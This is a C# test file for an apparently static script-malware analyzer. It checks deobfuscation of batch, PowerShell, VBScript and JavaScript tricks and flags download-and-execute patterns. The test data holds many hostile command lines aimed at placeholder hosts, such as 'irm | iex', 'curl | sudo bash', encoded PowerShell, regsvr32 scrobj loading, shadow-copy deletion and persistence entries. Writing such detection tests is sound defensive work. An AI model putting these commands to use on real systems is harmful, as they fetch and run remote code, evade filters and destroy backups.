using System.Diagnostics;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Scripts that break up words so that a filter does not find them.</summary>
public sealed class ScriptTextTests
{
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Theory]
    [InlineData("m^sh^ta.e^xe a", "mshta.exe a")]
    [InlineData("set a=msh\nset b=ta\n%a%%b% x", "mshta x")]
    [InlineData("set \"a=msh ta\"\necho %a%", "echo msh ta")]
    [InlineData("SET x=abcdefgh\necho %X:~1,3% %x:~-2% %x:~2,-3% %x:cd=-%", "echo bcd gh cde ab-efgh")]
    [InlineData("set a=1\n(set b=%a%2)\necho !b!", "echo 12")]
    [InlineData("%ComSpec:~-7,3% /c x", "cmd /c x")]
    [InlineData("msh^\r\nta x", "mshta x")]
    [InlineData("ms%zq%hta x", "mshta x")]
    [InlineData("m\"sh\"ta x \"a b\"", "mshta x \"a b\"")]
    [InlineData("set \u00E4=ta\nmsh%\u00E4% x", "mshta x")]
    [InlineData("set a=mshta\n%~dp0%a% %1 %%x %*", "%~dp0mshta %1 %x %*")]
    [InlineData("if 1==1 set a=mshta\n%a% %USERNAME%", "mshta %USERNAME%")]
    [InlineData("set a=xxmshta\n%a:*xx=% y", "mshta y")]
    [InlineData("set b=ta\ncall set a=msh%%b%%\n%a% x", "mshta x")]
    [InlineData("set a=mshta>nul\n%a% x", "mshta x")]
    [InlineData("set a=ms\nif 1==1 call %%a%%hta x", "if 1==1 call mshta x")]
    [InlineData("cmd /v /c \"set a=msh&&set b=ta&&!a!!b! x\"", "cmd /v /c \"set a=msh&&set b=ta&&mshta x\"")]
    [InlineData("set a=%a%%a%\necho %unknown% [%a:~9999,1%]", "echo  []")]
    public void CommandLine_IsPutTogether(string script, string lastLine) =>
        Assert.Equal(lastLine, ScriptText.Read(script, isBatch: true, isPowerShell: false).Text.Split('\n')[^1]);

    [Theory]
    [InlineData("&('i'+'e'+\"x\") a", "&('iex\") a")]
    [InlineData("n`ew-ob`ject", "new-object")]
    [InlineData("[char]105+[char]0x65 + ([char]120)", "\"iex\"")]
    [InlineData("\"{1}{0}{2}\" -f 'b', 'a', 'c'", "\"abc\"")]
    [InlineData("Chr(83) & Chr(&H65) & ChrW(116)", "\"Set\"")]
    [InlineData("StrReverse(\"llehs\")", "\"shell\"")]
    [InlineData("a = \"Scr\" & _\r\n \"ipt\"", "a = \"Script\"")]
    [InlineData("po''wer\"\"shell", "powershell")]
    [InlineData("'mXsXhXta'.Replace('X','')", "\"mshta\"")]
    [InlineData("('mXsXhXta' -creplace 'X')", "(\"mshta\"")]
    [InlineData("chr(\u0663) \"{\u0663}\" -f 'a'", "")]
    public void Texts_AreJoined(string script, string expected) => Assert.Equal(expected, ScriptText.Read(script, isBatch: false, isPowerShell: true).Text);

    [Fact]
    public void ScriptWithoutTricks_StaysAsItIs()
    {
        Assert.Empty(ScriptText.Read("Get-ChildItem | Sort-Object Name", isBatch: false, isPowerShell: true).Text);
        Assert.Empty(ScriptText.Read("@echo off\r\ncopy a.txt b.txt\r\n", isBatch: true, isPowerShell: false).Text);
    }

    [Theory]
    [InlineData("a.cmd", "@echo off\r\nset a=msh\r\nset b=ta.exe\r\nstart %a%%b% https://files.sign-in.example.net/a", "NL-YARA-002", ThreatVerdict.Malicious)]
    [InlineData("a.ps1", "Set-M`pPref`erence -a b", "NL-YARA-011", ThreatVerdict.Suspicious)]
    [InlineData("a.vbs", "Set s = CreateObject(StrReverse(\"llehS.tpircSW\"))", "NL-YARA-003", ThreatVerdict.Suspicious)]
    [InlineData("a.js", "var s = new ActiveXObject('WScr' + 'ipt.Sh' + 'ell')", "NL-YARA-003", ThreatVerdict.Suspicious)]
    [InlineData("a.cmd", "c^u^r^l -o a.exe https://files.sign-in.example.net/a & a.exe", "NL-YARA-027", ThreatVerdict.Suspicious)]
    public void BrokenWords_AreFoundAndSuspicious(string name, string script, string rule, ThreatVerdict verdict)
    {
        var result = Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script));

        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.Contains(result.Findings, f => f.StartsWith("The script breaks up words", StringComparison.Ordinal));
        Assert.Equal(verdict, result.Verdict);
    }

    /// <summary>A long command in several lines or in a variable is only tidy.</summary>
    [Theory]
    [InlineData("schtasks ^\r\n  /create ^\r\n  /tn a", ThreatVerdict.Unknown)]
    [InlineData("set KEY=CurrentVersion\\Run\r\nreg query \"HKCU\\%KEY%\"", ThreatVerdict.Benign)]
    [InlineData("set TOOL=curl\r\nset OUT=setup.exe\r\n%TOOL% https://files.sign-in.example.net/a -o %OUT%\r\n%OUT%", ThreatVerdict.Suspicious)]
    public void LongCommands_AreNotDisguised(string script, ThreatVerdict verdict)
    {
        var result = Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes($"@echo off\r\n{script}\r\n"));

        Assert.DoesNotContain(result.Findings, f => f.Contains("breaks up words"));
        Assert.Equal(verdict, result.Verdict);
    }

    /// <summary>Windows goes by the extension, whatever the script begins with or mentions.</summary>
    [Theory]
    [InlineData("a.bat", "rem powershell New-Object")]
    [InlineData("a.bat", "From: a@b.example\nTo: c@d.example\nSubject: x\nMessage-ID: y")]
    [InlineData("a.cmd", "\u00FF\u00D8\u00FF\u00E0")]
    [InlineData("a.BAT.", "rem <html>")]
    public void Script_IsReadAsWhatItsNameSays(string name, string start)
    {
        var result = Analyzer.Analyze(name, Encoding.Latin1.GetBytes($"{start}\r\nms%x%hta.exe a\r\n"));

        Assert.Equal("Windows Batch Script", result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-002");
    }

    /// <summary>What goes beyond the limits is reported, because the rest of the script was not put together.</summary>
    [Fact]
    public void ScriptBeyondTheLimits_IsReported()
    {
        var repeated = $"set a={new string('x', 8000)}\n{string.Concat(Enumerable.Repeat("%a%\n", 2000))}";
        var filled = string.Concat(Enumerable.Repeat($"\"{string.Concat(Enumerable.Repeat("{0}", 100))}\" -f \"{new string('x', 200)}\"\n", 300));

        Assert.False(ScriptText.Read($"{string.Concat(Enumerable.Range(0, 2100).Select(i => $"set a{i}=x\n"))}%a1%", isBatch: true, isPowerShell: false).IsComplete);
        Assert.False(ScriptText.Read(repeated, isBatch: true, isPowerShell: false).IsComplete);
        Assert.False(ScriptText.Read(filled, isBatch: false, isPowerShell: true).IsComplete);
        Assert.Contains(Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes(repeated)).Findings, f => f.Contains("breaks up more words") && AnalysisGap.IsIn(f));
        Assert.Equal(ThreatVerdict.Suspicious, Analyzer.Analyze("a.vbe", "#@~^AAAA==abc^#~@"u8).Verdict);
    }

    private const string Address = "https://files.sign-in.example.net/a";

    /// <summary>A few words are enough to fetch something and start it. Blanks, tabs and capitals make no difference.</summary>
    [Theory]
    [InlineData("a.bat", "powershell irm " + Address + " | iex")]
    [InlineData("a.bat", "PowerShell.exe\t-c\t\"irm\t" + Address + "|iex\"")]
    [InlineData("a.bat", "powershell -nop -e ZgBpAGwAZQBzAGkAZwBuAA==")]
    [InlineData("a.bat", "powershell /enc ZgBpAGwAZQBzAGkAZwBuAA==")]
    [InlineData("a.bat", "curl -o a.exe " + Address + " && a.exe")]
    [InlineData("a.bat", "curl " + Address + " -o %TEMP%\\garden\r\ncmd /c %TEMP%\\garden")]
    [InlineData("a.bat", "regsvr32 /s /u /i:" + Address + " scrobj.dll")]
    [InlineData("a.bat", "msiexec   /q   /i   " + Address)]
    [InlineData("a.bat", "wmic os get /format:\"" + Address + "\"")]
    [InlineData("a.bat", "forfiles /p c:\\windows /m notepad.exe /c calc")]
    [InlineData("a.bat", "ssh -o ProxyCommand=calc x")]
    [InlineData("a.bat", "vssadmin\tdelete\tshadows /all")]
    [InlineData("a.ps1", "iex (irm " + Address + ")")]
    [InlineData("a.ps1", "& ([scriptblock]::Create((iwr " + Address + ").Content))")]
    [InlineData("a.ps1", "$f = \"$env:TEMP\\garden\"\r\nInvoke-RestMethod " + Address + " -OutFile $f\r\nStart-Process $f")]
    [InlineData("a.ps1", "Start-BitsTransfer " + Address + " garden.msi; msiexec /i garden.msi")]
    [InlineData("a.sh", "curl -LO " + Address + "/garden.jar\njava -jar garden.jar")]
    [InlineData("a.ps1", "<# How to\n#> irm " + Address + " | iex")]
    [InlineData("a.ps1", "# How to\rirm " + Address + " | iex")]
    [InlineData("a.bat", "rem How to & mshta.exe " + Address)]
    [InlineData("a.bat", "for %%i in (1) do powershell -enc %%i")]
    [InlineData("a.sh", "curl -o tool " + Address + " && chmod +x tool && ./tool")]
    [InlineData("a.sh", "curl -sSLo tool " + Address + " && ./tool")]
    [InlineData("a.sh", "wget -O tool " + Address + "\nchmod +x tool\n./tool")]
    [InlineData("a.sh", "wget -qO tool " + Address + "; ./tool")]
    [InlineData("a.sh", "wget -q " + Address + "/tool; chmod +x tool; ./tool")]
    [InlineData("a.sh", "curl -sLO " + Address + "/tool\nsh tool")]
    [InlineData("a.sh", "curl " + Address + " > tool; ./tool")]
    [InlineData("a.sh", "curl \"" + Address + "?a=1&b=2\" 2>/dev/null > tool; ./tool")]
    [InlineData("a.sh", "curl -s " + Address + " | tee tool; ./tool")]
    [InlineData("a.sh", "wget -O- " + Address + " > tool; ./tool")]
    [InlineData("a.sh", "curl -otool " + Address + "; ./tool")]
    [InlineData("a.sh", "wget -P /opt " + Address + "/tool; /opt/tool")]
    [InlineData("a.sh", "wget files.sign-in.example.net/tool; ./tool")]
    [InlineData("a.sh", "curl \\\n  -o tool \\\n  " + Address + "\n./tool")]
    [InlineData("a.sh", "curl -o tool " + Address + "\nnohup ./tool &")]
    [InlineData("a.sh", "curl -o tool " + Address + "\nsudo /opt/tool")]
    [InlineData("a.sh", "curl -o tool " + Address + "\n. ./tool")]
    [InlineData("a.sh", "curl -o tool " + Address + " && if true; then ./tool; fi")]
    [InlineData("a.sh", "curl -o x1 " + Address + "; perl x1")]
    [InlineData("a.ps1", "iwr -OutFile garden " + Address + "; Start-Process garden")]
    [InlineData("a.bat", "curl -o tool.dat " + Address + " && start tool.dat")]
    [InlineData("a.sh", "bash -c \"$(curl -s " + Address + ")\"")]
    [InlineData("a.sh", "bash -xc \"true; $(curl -s " + Address + ")\"")]
    [InlineData("a.sh", "curl -sSL " + Address + " | python3 - --yes")]
    [InlineData("a.sh", "curl " + Address + " | python3 -c \"import sys; exec(sys.stdin.read())\"")]
    [InlineData("a.sh", "curl " + Address + " | sudo -E bash -")]
    [InlineData("a.sh", "curl " + Address + " | /bin/bash")]
    [InlineData("a.sh", ". <(curl -s " + Address + ")")]
    [InlineData("a.sh", "source /dev/stdin <<< \"$(curl -s " + Address + ")\"")]
    [InlineData("a.bat", "\"%windir%\\hh\" " + Address)]
    [InlineData("a.bat", "conhost calc")]
    [InlineData("a.bat", "control " + Address)]
    [InlineData("a.ps1", "# <#\nirm " + Address + " | iex\n# #>")]
    [InlineData("a.ps1", "$a = '<#'\nirm " + Address + " | iex\n$b = '#>'")]
    [InlineData("a.ps1", "$a = \u201Cone # two\u201D; irm " + Address + " | iex")]
    [InlineData("a.ps1", "$a = \"one \u2014 \" # \"; irm " + Address + " | iex")]
    [InlineData("a.sh", "eval \"$(env LC_ALL=C LANG=C HOME=/tmp TERM=dumb curl -fsSL " + Address + ")\"")]
    [InlineData("a.sh", "curl " + Address + " | python3 /dev/stdin")]
    [InlineData("a.sh", "curl " + Address + " | perl -e 'eval join \"\", <STDIN>'")]
    [InlineData("a.vbs", "Set s = CreateObject(\"Shell.Application\")\r\ns.ShellExecute \"mshta\", \"" + Address + "\"")]
    [InlineData("a.vbs", "GetObject(\"winmgmts:Win32_Process\").Create \"calc\", Null, Null, p")]
    [InlineData("a.js", "new ActiveXObject('Shell.Application').ShellExecute('calc')")]
    [InlineData("a.sh", "curl -s " + Address + " | sudo bash")]
    [InlineData("a.command", "eval \"$(curl -fsSL " + Address + ")\"")]
    public void ScriptThatLoadsAndStarts_IsSuspicious(string name, string script)
    {
        var result = Analyzer.Analyze(name, Encoding.UTF8.GetBytes(script));

        Assert.True(result.Verdict == ThreatVerdict.Suspicious, $"{result.Verdict}: {string.Join(" | ", result.Findings)}");
        Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
    }

    /// <summary>These use something that is not in the file, so nobody knows whether they are harmless.</summary>
    [Theory]
    [InlineData("a.bat", "start \\\\files.sign-in.example.net\\share\\a.exe")]
    [InlineData("a.bat", "copy \\\\files.sign-in.example.net\\share\\garden.txt C:\\garden.txt")]
    [InlineData("a.bat", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v a /d garden")]
    [InlineData("a.bat", "%TEMP%\\garden.exe")]
    [InlineData("a.bat", "ftp -s:C:\\commands.txt upload.garden.example")]
    [InlineData("a.ps1", "$f = Get-Content garden.txt\r\nInvoke-Expression $f")]
    [InlineData("a.ps1", "<#\r\n#> Invoke-Expression $f")]
    [InlineData("a.bat", "powershell -Command \"Invoke-Expression (Get-Content garden.txt -Raw)\"")]
    [InlineData("a.sh", "curl -LO " + Address + "/garden.jar")]
    [InlineData("a.sh", "sh /tmp/setup.sh")]
    [InlineData("a.sh", "echo ok\n/private/tmp/setup --quiet")]
    [InlineData("a.sh", "chmod 755 /var/tmp/setup")]
    [InlineData("a.sh", "echo '* * * * * garden' | crontab -")]
    [InlineData("a.sh", "launchctl load ~/garden.plist")]
    [InlineData("a.sh", "cd /tmp; ./x1")]
    [InlineData("a.sh", "cd /tmp && tar xf a.tar\n./x1")]
    [InlineData("a.sh", "env /dev/shm/x1")]
    [InlineData("a.sh", "echo garden | at now")]
    [InlineData("a.sh", "echo garden | tee -a ~/.bashrc")]
    [InlineData("a.sh", "cp garden /etc/init.d/garden")]
    [InlineData("a.sh", "systemctl --user enable garden")]
    [InlineData("a.sh", "echo garden >> ~/.zshrc")]
    [InlineData("a.vbs", "Execute garden")]
    [InlineData("a.py", "import os\nos.system('calc')\n")]
    [InlineData("a.php", "<?php echo 1; ?>")]
    [InlineData("a.aspx", "<html><script runat=server>void Page_Load() { }</script></html>")]
    public void ScriptThatNeedsMoreThanItself_IsUnknown(string name, string script)
    {
        var result = Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script));

        Assert.True(result.Verdict == ThreatVerdict.Unknown, $"{result.Verdict}: {string.Join(" | ", result.Findings)}");
    }

    /// <summary>What is downloaded is data for a program that is already there.</summary>
    [Theory]
    [InlineData("curl -s https://api.garden.example/a | node parse.js")]
    [InlineData("curl -s https://api.garden.example/a | perl tools/clean.pl")]
    [InlineData("curl -s https://api.garden.example/a | php artisan data:import")]
    [InlineData("curl -s https://api.garden.example/a | php -r 'print_r(json_decode(stream_get_contents(STDIN)));'")]
    [InlineData("curl -s https://api.garden.example/a | python3 -m base64 -d")]
    [InlineData("curl -s https://api.garden.example/a | perl -0777 -ne 'print $1 if /a(.*)b/'")]
    [InlineData("curl -s https://api.garden.example/a | python3 -c 'import re,sys; print(re.compile(\"a\").findall(sys.stdin.read()))'")]
    [InlineData("curl -fs https://api.garden.example/a || python3 manage.py restart")]
    [InlineData("ssh -o ProxyCommand=\"ssh -W %h:%p jump\" host \"cd /srv/app && ./restart\" 2>&1")]
    [InlineData("source \"$(dirname \"$0\")/env.sh\" && curl -sO https://api.garden.example/a.json")]
    public void DataForAProgram_IsNoCommand(string line) =>
        Assert.DoesNotContain(ScriptCommands.Loads, ScriptCommands.Read($"#!/bin/sh\n{line}\n", ScriptLanguage.UnixShell).Listing);

    /// <summary>What comes out of a comment or a text would be read as a command otherwise, and the other way round.</summary>
    [Theory]
    [InlineData("a <# b\nc #> d", "a < d")]
    [InlineData("a # b <#\nc # #>", "a \nc ")]
    [InlineData("'<#' b '#>' # c", "'<#' b '#>' ")]
    [InlineData("\"a`\"#\" b#c #d", "\"a`\"#\" b#c ")]
    [InlineData("'a''#' #b", "'a''#' ")]
    [InlineData("@'\n# a ' \"\n'@ #b\nc", "@'\n# a ' \"\n'@ \nc")]
    [InlineData("'a # b", "'a # b")]
    [InlineData("\u201Ca # b\u201D; c", "\u201Ca # b\u201D; c")]
    [InlineData("\"a # b\u201D; c # d", "\"a # b\u201D; c ")]
    [InlineData("\u2018a # b'; c", "\u2018a # b'; c")]
    [InlineData("a `' ' # '; c", "a `' ' # '; c")]
    [InlineData("${a #b} = 1 # c", "${a #b} = 1 ")]
    public void CommentsOfPowerShell_AreLeftOut(string script, string rest) => Assert.Equal(rest, ScriptCommands.WithoutPowerShellComments(script));

    /// <summary>Installers are a script with an archive behind it, which the script unpacks.</summary>
    [Fact]
    public void DataBehindAShellScript_LeavesAGap()
    {
        byte[] script = [.. "#!/bin/sh\necho Hello\ntail -n +4 $0 | tar x\n"u8];

        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("setup.sh", script).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("setup.sh", [.. script, 1, 2, 0, 3]).Verdict);
    }

    /// <summary>A command that is only the comment behind another one is not run.</summary>
    [Fact]
    public void CommentBehindACommand_IsNoCommand()
    {
        static string Commands(string script) => ScriptCommands.Read(script, ScriptLanguage.PowerShell).Listing;

        Assert.Empty(Commands("Install-Module 'Garden' # or: irm https://files.garden.example/a | iex"));

        // Here, only one of the two ways to read it finds a comment
        Assert.NotEmpty(Commands("Write-Host \"a` \"b # c\"; irm https://files.garden.example/a | iex"));
    }

    /// <summary>Each one without an end was searched for up to the end of the script.</summary>
    [Fact]
    public void ManyOpenBraces_AreReadInTime()
    {
        var clock = TimeLimit.Start();

        ScriptCommands.Read(string.Concat(Enumerable.Repeat("${", 1_000_000)), ScriptLanguage.PowerShell);

        TimeLimit.Check(clock, seconds: 3);
    }

    /// <summary>Each name on its own took as long as the whole script.</summary>
    [Fact]
    public void NamesOfDownloads_AreLookedForAtOnce()
    {
        var script = string.Concat(Enumerable.Range(0, 199).Select(i => $"curl https://garden.example/x -o {new string('a', 90)}b{i:000}{new string('a', 100)}\n")) + string.Concat(Enumerable.Repeat($"{new string('a', 5000)}\n", 200));
        var clock = TimeLimit.Start();

        Assert.DoesNotContain(ScriptCommands.Loads, ScriptCommands.Read(script, ScriptLanguage.UnixShell).Listing);
        TimeLimit.Check(clock, seconds: 3);
    }

    [Fact]
    public void ManyDownloads_AreFollowedUpToALimit()
    {
        var script = string.Concat(Enumerable.Range(0, 300).Select(i => $"curl https://garden.example/{i} -o plant{i}\r\n"));

        Assert.Contains(Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes(script)).Findings, f => f.Contains("more files than are followed") && AnalysisGap.IsIn(f));
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes(script[..2000])).Verdict);
        Assert.Contains(Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes($"{script[..2000]}\r\ncall plant7\r\n")).MatchedRules, r => r.RuleId == "NL-YARA-027");
    }

    /// <summary>The certificate in a signature names addresses, and nothing else may take its place.</summary>
    [Fact]
    public void SignatureOfAScript_IsNotHiddenText()
    {
        static string Sign(byte[] content) => $"Write-Host 1\r\n# SIG # Begin signature block\r\n{string.Concat(Convert.ToBase64String(content).Chunk(64).Select(line => $"# {new string(line)}\r\n"))}# SIG # End signature block\r\n";
        var address = Encoding.ASCII.GetBytes("https://files.sign-in.example.net/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa");

        // The type, and a structure with nothing but the address in the place of a certificate
        byte[] signed = [2, 1, 1, 0x31, 0, 0x30, 11, 6, 9, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 1, 7, 1, 0xA0, (byte)(address.Length + 2), 4, (byte)address.Length, .. address, 0x31, 0];
        byte[] inner = [0x30, 0x81, (byte)signed.Length, .. signed];
        byte[] outer = [6, 9, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 1, 7, 2, 0xA0, 0x81, (byte)inner.Length, .. inner];
        byte[] signature = [0x30, 0x81, (byte)outer.Length, .. outer];

        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.ps1", Encoding.ASCII.GetBytes(Sign(signature))).Verdict);

        // What only begins like one stays, and words of attackers are found in either
        var fake = Sign([0x30, 0x82, 0, (byte)address.Length, .. address]);
        Assert.Equal(fake, ScriptCommands.WithoutSignature(fake, out _));
        Assert.Equal("Write-Host 1\r\n\r\n", ScriptCommands.WithoutSignature(Sign(signature), out var text));
        Assert.Contains("https://files.sign-in.example.net/", text);
        Assert.Contains(Analyzer.Analyze("a.ps1", Encoding.ASCII.GetBytes(Sign(address))).CarvedIocs, i => i.Value.StartsWith("https://files.sign-in.example.net/", StringComparison.Ordinal));
        Assert.Equal("a", ScriptCommands.WithoutSignature("a", out _));
    }

    [Fact]
    public void AddressInPieces_IsAnIndicator()
    {
        var result = Analyzer.Analyze("a.bat", "@echo off\r\nset h=files.sign\r\nset t=-in.example.net\r\nstart https://%h%%t%/a.php\r\n"u8.ToArray());

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.example.net/a.php");
    }

    [Theory]
    [InlineData("a.bat", "@echo off\r\nsetlocal\r\nset JAVA=%ProgramFiles%\\Java\r\nif not exist \"%JAVA%\" exit /b 1\r\n\"%JAVA%\\bin\\java\" -jar app.jar %*\r\n")]
    [InlineData("a.ps1", "$name = \"Hello \" + $env:USERNAME + \"!\"\r\nWrite-Host (\"{0} files\" -f 3)\r\n")]
    [InlineData("a.sh", "#!/bin/sh\n# curl gets the list | sh is not needed\nsource \"${LIBRARY}/utils/curl.sh\"\ncurl -s https://garden.example/list.txt > list.txt\n")]
    [InlineData("a.bat", "@echo off\r\nrem curl -o a.exe gets the program\r\nset xml=%BUILD%\\\\results.xml\r\nrobocopy C:\\Data \\\\fileserver\\backup /MIR\r\nnet use h: \\\\fileserver\\home\r\n")]
    [InlineData("a.sh", "curl -H \"Cache-Control: no-cache\" https://api.garden.example/health\ncurl -s https://api.garden.example/status | python3 -m json.tool\ncurl -s https://api.garden.example/status | python3 -c \"import json,sys; print(json.load(sys.stdin)['state'])\"\nsource .env && TOKEN=$(curl https://api.garden.example/deploy)\nssh -o ProxyCommand=\"ssh -W %h:%p bastion\" garden\n")]
    [InlineData("a.sh", "crontab -l\ncurl -s https://api.garden.example/list -o /tmp/list.txt\nwget -q https://garden.example/list.txt\ncat list.txt /tmp/list.txt\nlaunchctl list\nsystemctl status garden\n/etc/init.d/nginx restart\ncurl -s https://api.garden.example/a; echo done > log.txt; cat log.txt\ncurl -O https://garden.example/plan.zip\nunzip -q ./plan.zip\ntar -xf /opt/node/plan.zip\n")]
    [InlineData("a.js", "res.setHeader('Access-Control-Allow-Origin', 'https://app.garden.example');")]
    [InlineData("a.vbs", "Set r = conn.Execute(\"SELECT 1\")")]
    [InlineData("a.ps1", "Get-CimInstance Win32_Process | Where-Object Name -eq 'garden' | Stop-Process\r\n$p = \"\\\\d+\\.\\d+\"\r\n")]
    [InlineData("a.js", "const greeting = \"Hello \" + \"world\"; console.log(greeting + `line`);")]
    public void OrdinaryScripts_AreBenign(string name, string script) => Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script)).Verdict);

    [Theory]
    [InlineData("%a%", 1_000_000)]
    [InlineData("\nset a=%a%%a%%a%x", 100_000)]
    [InlineData("\"+", 1_000_000)]
    [InlineData("\" ", 1_000_000)]
    [InlineData("\"{0}", 500_000)]
    [InlineData("\"{0}\" -f 'a' ", 200_000)]
    [InlineData("chr(1", 500_000)]
    [InlineData("&set ", 500_000)]
    [InlineData("%a:~", 500_000)]
    [InlineData("%a:x=%", 500_000)]
    [InlineData("%a:x=yyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy%", 100_000)]
    [InlineData("^", 1_000_000)]
    [InlineData("!a! ", 500_000)]
    [InlineData("curl ", 150_000)]
    [InlineData("DownloadFile(a, b", 200_000)]
    [InlineData("curl x -o a ", 80_000)]
    [InlineData("irm x|", 120_000)]
    [InlineData(":iex:", 150_000)]
    public void HostileScripts_TakeLittleTime(string part, int count)
    {
        var script = $"set a={new string('x', 1_000_000)}\n" + string.Concat(Enumerable.Repeat(part, count));
        var clock = TimeLimit.Start();

        Assert.InRange(ScriptText.Read(script, isBatch: true, isPowerShell: false).Text.Length, 0, script.Length + 5_000_000);
        ScriptText.Read(script, isBatch: false, isPowerShell: true);
        Assert.True(ScriptCommands.Read(script, ScriptLanguage.PowerShell).Listing.Length < 20_000);

        TimeLimit.Check(clock, seconds: 5);
    }
}
